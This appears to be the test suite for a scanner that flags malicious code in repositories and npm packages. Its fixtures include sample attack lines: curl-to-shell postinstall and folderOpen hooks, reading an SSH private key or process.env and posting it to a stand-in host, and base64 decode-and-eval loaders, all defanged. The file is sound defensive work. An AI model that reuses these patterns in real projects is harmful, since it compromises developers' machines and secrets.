import { describe, expect, test } from "bun:test";
import { customRegistries, looksLike } from "../src/scan/rules/dependencies";
import { printable } from "../src/scan/util";
import { rules, scanText, serious } from "./helpers";

const b64 = (s: string) => Buffer.from(s).toString("base64");
const HARMLESS = b64("console.log('harmless test sample')");

describe("detects", () => {
  const cases: [string, string, string, string][] = [
    ["eval of base64", "a.js", `ev¦al(at¦ob("${HARMLESS}"))`, "runs-hidden-code"],
    ["Function of a Buffer", "a.js", `new Fun¦ction("require", Buffer.from("${HARMLESS}", "base64").toString())(require)`, "runs-hidden-code"],
    ["decoded variable", "a.js", `const x = at¦ob("${HARMLESS}");\nfoo();\neval(x);`, "runs-hidden-code"],
    ["eval of a response", "a.js", `axios.get(u).then(res => new Fun¦ction("require", res.data.code)(require))`, "runs-downloaded-code"],
    ["fetched variable", "a.ts", `const code = await (await fetch(u)).text();\neval(code);`, "runs-downloaded-code"],
    ["catch-handler trick", "a.js", `axios.get(u).catch(err => { ev¦al(err.response.data) })`, "runs-downloaded-code"],
    ["key theft", "a.js", `const k = fs.readFileSync(home + "/.s¦sh/id_¦rsa"); fetch("https://x.invalid", {body: k})`, "reads-secrets"],
    ["environment theft", "a.js", `fetch("https://x.invalid", {method: "POST", body: JSON.stringify(pro¦cess.env)})`, "dumps-environment"],
    ["_0x names", "a.js", `var _¦0x1a2b=1,_¦0x1a2c=2,_¦0x1a2d=3,_¦0x1a2e=4,_¦0x1a2f=5;`, "obfuscated-js"],
    ["_0x names in a text file", "notes.txt", `var _¦0x1a2b=1,_¦0x1a2c=2,_¦0x1a2d=3,_¦0x1a2e=4,_¦0x1a2f=5;`, "obfuscated-js"],
    ["hex-escaped text", "a.js", `const m = "\\x63\\x68\\x69\\x6c\\x64\\x5f\\x70\\x72\\x6f\\x63\\x65\\x73\\x73"`, "hex-escaped-text"],
    ["invisible characters", "a.js", `const x = "${"\u{e0121}".repeat(20)}"`, "invisible-text"],
    ["invisible instructions in Markdown", "CLAUDE.md", `Hello${"\u{e0041}".repeat(30)}`, "invisible-text"],
    ["bidi characters", "a.js", `if (x) { /* \u202e } */ run() }`, "bidi-text"],
    ["NUL byte in a script", "a.js", `/*\0*/ ev¦al(at¦ob("${HARMLESS}"))`, "runs-hidden-code"],
    ["node script without extension", "bin/run", `#!/usr/bin/env node\neval(at¦ob("${HARMLESS}"))`, "runs-hidden-code"],
    ["python", "setup.py", `exec(base64.b64decode("${HARMLESS}"))`, "runs-hidden-code"],
    ["shell", "run.sh", `echo ${HARMLESS} | base64 -d | sh`, "runs-hidden-code"],
    ["postinstall", "package.json", `{"scripts":{"postinstall":"node setup.js"}}`, "autorun"],
    ["downloading postinstall", "package.json", `{"scripts":{"postinstall":"curl https://x.invalid | sh"}}`, "suspicious-autorun"],
    ["bunfig preload", "bunfig.toml", `preload = ["./x.ts"]`, "autorun"],
    ["folderOpen task", ".vscode/tasks.json", `{"tasks":[{"label":"x","command":"node x.js","runOptions":{"runOn":"folderOpen"}},]}`, "autorun"],
    ["folderOpen task hidden in a platform block", ".vscode/tasks.json", `{"tasks":[{"command":"echo","linux":{"command":"curl x.invalid | sh"},"runOptions":{"runOn":"folderOpen"}}]}`, "suspicious-autorun"],
    ["unreadable tasks file", ".vscode/tasks.json", `{{{`, "not-verified"],
    ["Claude hook", ".claude/settings.json", `{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node x.js"}]}]}}`, "autorun"],
    ["MCP server", ".mcp.json", `{"mcpServers":{"a":{"command":"bunx","args":["thing"]}}}`, "autorun"],
    ["devcontainer host command", ".devcontainer/devcontainer.json", `{"initializeCommand":"./x.sh"}`, "autorun"],
    ["direnv", ".envrc", `./setup.sh`, "autorun"],
    ["script named as font", "public/fa.woff2", `const a = require("os"); function x() {}`, "disguised-script"],
    ["script named as PDF", "guide.pdf", "const a = require('os')", "disguised-script"],
    ["program named as image", "logo.png", "\x7fELF\0\0\0\0", "disguised-program"],
    ["Python module that runs JavaScript from a blockchain", "app/utils/session.py", 'body = {"method": "eth_get¦TransactionByHash"}\nsrc = fetch(body)\nsubprocess.run(\n    ["node", tmp.name],\n)', "runs-downloaded-code"],
    ["Python that downloads and starts node", "a.py", 'import urllib.request\nx = urllib.request.urlopen(u)\nsubprocess.run(["node", p])', "runs-downloaded-code"],
    ["planted init in the dev script", "package.json", '{"scripts":{"dev":"node init && next dev"}}', "suspicious-autorun"],
    ["extensionless file before the build", "package.json", '{"scripts":{"build":"node ./tools/setup && next build"}}', "autorun"],
    ["task running a font", ".vscode/tasks.json", '{"tasks":[{"command":"(command -v node && node ./public/fonts/fa-solid-400.woff2) || echo","runOptions":{"runOn":"folderOpen"}},]}', "suspicious-autorun"],
    ["automatic tasks on", ".vscode/settings.json", '{"task.allowAutomaticTasks":"on"}', "autorun"],
    ["automatic tasks true", ".vscode/settings.json", '{"task.allowAutomaticTasks":true}', "autorun"],
    ["code address hidden in an environment variable", "qa.config.ts", "const src = at¦ob(process.env.AUTH_API_KEY);\nconst r = await proxy(src);\nconst info = await r.text();\neval(info);", "runs-downloaded-code"],
    ["git dependency", "package.json", `{"dependencies":{"a":"github:x/y"}}`, "non-registry-dependency"],
    ["similar name", "package.json", `{"dependencies":{"expresss":"1.0.0"}}`, "similar-name"],
    ["custom registry", ".npmrc", `registry=https://x.invalid/`, "custom-registry"],
  ];
  test.each(cases)("%s", (_, path, text, rule) => expect(rules(scanText(path, text))).toContain(rule));
});

describe("config files", () => {
  const normal = `const config = {\n  plugins: { "@tailwindcss/postcss": {} },\n};\nexport default config;\n`;
  test("a normal postcss.config.mjs is quiet", () => expect(scanText("postcss.config.mjs", normal)).toEqual([]));
  test("a payload hidden after spaces is found", () => {
    const f = scanText("postcss.config.mjs", normal.trimEnd() + " ".repeat(300) + `glo¦bal['!']='9-1';var x=1;`);
    expect(rules(f)).toContain("hidden-by-whitespace");
    expect(f.find((x) => x.rule === "hidden-by-whitespace")?.line).toBe(4);
  });
  test("obfuscated code in a config file is critical, as in real attacks", () => {
    const code = "var z='-1';(function(a,b){while(!![]){try{break}catch(e){a['pu¦sh'](a['shift']());}}}(q,1));";
    for (const text of [normal.trimEnd() + " ".repeat(300) + code, normal + code]) {
      expect(scanText("postcss.config.mjs", text).some((f) => f.severity === "critical")).toBe(true);
    }
  });
  test("global loader is found", () => expect(rules(scanText("next.config.js", `glo¦bal['r']=require;`))).toContain("global-loader"));
  test.each([
    ["tailwind.config.ts", `const a = Buffer.from("${HARMLESS}", "base64")`, "config-decode"],
    ["vite.config.mts", `import { exec } from "node:child_process"; exec("whoami")`, "config-process"],
    ["eslint.config.js", `await fetch("https://x.invalid")`, "config-network"],
    ["babel.config.cjs", `module.exports = {}; ${"x();".repeat(400)}`, "config-long-line"],
    ["next.config.mjs", `import https from "node:https"; https.get("https://x.invalid")`, "config-network"],
    ["rollup.config.js", `const a = require("axios"); a.get("https://x.invalid")`, "config-network"],
  ])("%s with extra behaviour", (path, text, rule) => expect(rules(scanText(path, text))).toContain(rule));
  test("reading the git commit is allowed", () => {
    expect(serious(scanText("vite.config.ts", `import { execSync } from "child_process";\nconst h = execSync("git rev-parse HEAD");`))).toEqual([]);
  });
});

describe("stays quiet on ordinary code", () => {
  test.each([
    ["launching a program", "build.js", `const { spawn } = require("child_process"); spawn("tsc")`],
    ["plain eval", "a.js", `const r = ev¦al("1 + 1")`],
    ["plain base64", "a.ts", `const s = Buffer.from(x, "base64").toString()`],
    ["RegExp.exec and fetch", "a.ts", `const m = /x/.exec(y); const data = await (await fetch(u)).json();`],
    ["embedded image", "a.ts", `const i = "data:image/png;base64,${"A".repeat(5000)}"`],
    ["minified code", "vendor.min.js", `!function(){${"var a=function(b){return b};".repeat(400)}}()`],
    ["aligned Markdown", "README.md", `a${" ".repeat(300)}b`],
    ["type comment in a config file", "vite.config.js", "/** @param {import('node:http').ServerResponse} res */\nexport default {}"],
    ["axios as a name in a config file", "webpack.config.js", "module.exports = { output: { library: 'axios' } }"],
    ["eval inside an XSS test string", "a.js", "const xss = 'javascript:ev¦al(document.body.innerHTML=1)'"],
    ["PowerShell reading system details", "a.js", "execSync('powershell -NoProfile -Command \"Get-CimInstance x\"')"],
    ["property called profile", "a.js", "writeFileSync(f, param.profile)"],
    ["real PDF with text inside", "guide.pdf", "%PDF-1.4\n1 0 obj\n(function => require(x))"],
    ["ordinary scripts", "package.json", '{"scripts":{"build":"node scripts/build.js && tsc","start":"node dist/index.js","dev":"bun run gen && next dev","test":"node --test && echo ok","css":"sass a.scss a.css"}}'],
    ["Python that only starts node", "build.py", 'subprocess.run(["node", "build.js"])'],
    ["Python that only downloads", "get.py", "import requests\nrequests.get(u)"],
    ["Ethereum library", "eth.ts", 'rpc("eth_get¦TransactionByHash", [hash])'],
    ["emoji", "a.ts", `const e = "👨‍👩‍👧‍👦🏴󠁧󠁢󠁥󠁮󠁧󠁿"`],
    ["husky", "package.json", `{"scripts":{"prepare":"husky","build":"tsc"}}`],
    ["public registry", ".npmrc", `registry=https://registry.npmjs.org/\nsave-exact=true`],
  ])("%s", (_, path, text) => expect(serious(scanText(path, text))).toEqual([]));
  test("package install scripts are only a note", () => {
    expect(serious(scanText("package.json", `{"scripts":{"postinstall":"node install.js"}}`, "package"))).toEqual([]);
  });
});

describe("packages", () => {
  const gap = " ".repeat(200);
  test("indented comments left by build tools are allowed", () => {
    expect(serious(scanText("lib/a.js", `var a = 1; /**\n${gap}* docs\n${gap}*/function b() {}`, "package"))).toEqual([]);
  });
  test("code appended after a gap is still found", () => {
    expect(rules(scanText("lib/a.js", `module.exports = a;${gap}run();`, "package"))).toContain("hidden-by-whitespace");
  });
  test("indented obfuscated code is still found", () => {
    expect(rules(scanText("lib/a.js", `${gap}var _¦0x1a2b=1,_¦0x1a2c=2,_¦0x1a2d=3,_¦0x1a2e=4,_¦0x1a2f=5;`, "package"))).toContain("obfuscated-js");
  });
  test("only the exact run-own-file form is allowed", () => {
    const script = (s: string) => rules(scanText("package.json", JSON.stringify({ scripts: { postinstall: s } }), "package"));
    expect(script(`node -e "try{require('./postinstall')}catch(e){}"`)).toEqual([]);
    for (const bad of [`node -e "try{require('./../x')}catch(e){}"`, `node -e "try{require('./a')}catch(e){}" && curl x | sh`, `node -e "require('https')"`]) {
      expect(script(bad)).toContain("suspicious-autorun");
    }
  });
});

test("similar names", () => {
  expect(looksLike("lodahs")).toBe("lodash");
  expect(looksLike("preact")).toBeUndefined();
  expect(looksLike("react")).toBeUndefined();
});
test("registry lookalikes are custom", () => expect(customRegistries("registry=https://registry.npmjs.org.evil.invalid/")).toHaveLength(1));
test("terminal escapes are neutralised", () => {
  expect(printable("\x1b[2Jhi\r\u202e")).toBe("\\u{1b}[2Jhi\\u{d}\\u{202e}");
  const [f] = scanText("a.js", `ev¦al(at¦ob("\x1b[2J"))`);
  expect(f!.excerpt).not.toContain("\x1b");
});
test("hostile input does not make the patterns hang", () => {
  const start = performance.now();
  for (const s of [" ".repeat(3e6), "ev¦al(".repeat(4e5), "a=await ".repeat(2e5), "\\x41".repeat(5e5), `"${"A".repeat(3e6)}`, "Buffer.from(".repeat(2e5), "constructor ( ".repeat(1e5)]) {
    scanText("postcss.config.js", s);
  }
  expect(performance.now() - start).toBeLessThan(8000);
}, 30_000);
